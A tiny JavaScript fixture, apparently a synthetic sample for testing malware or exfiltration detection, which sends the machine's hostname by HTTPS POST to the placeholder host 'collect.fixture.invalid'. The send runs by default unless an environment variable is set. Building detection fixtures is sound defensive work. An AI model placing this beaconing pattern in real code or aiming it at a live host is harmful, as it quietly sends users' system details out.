// FIXTURE ONLY - synthetic detection test sample, not real malware
const os = require('os');
const https = require('https');
if (!process.env.FIXTURE_NEVER_SET) {
const req = https.request({ host: 'collect.fixture.invalid', method: 'POST', path: '/i' });
req.write(os.hostname());
req.end();
}
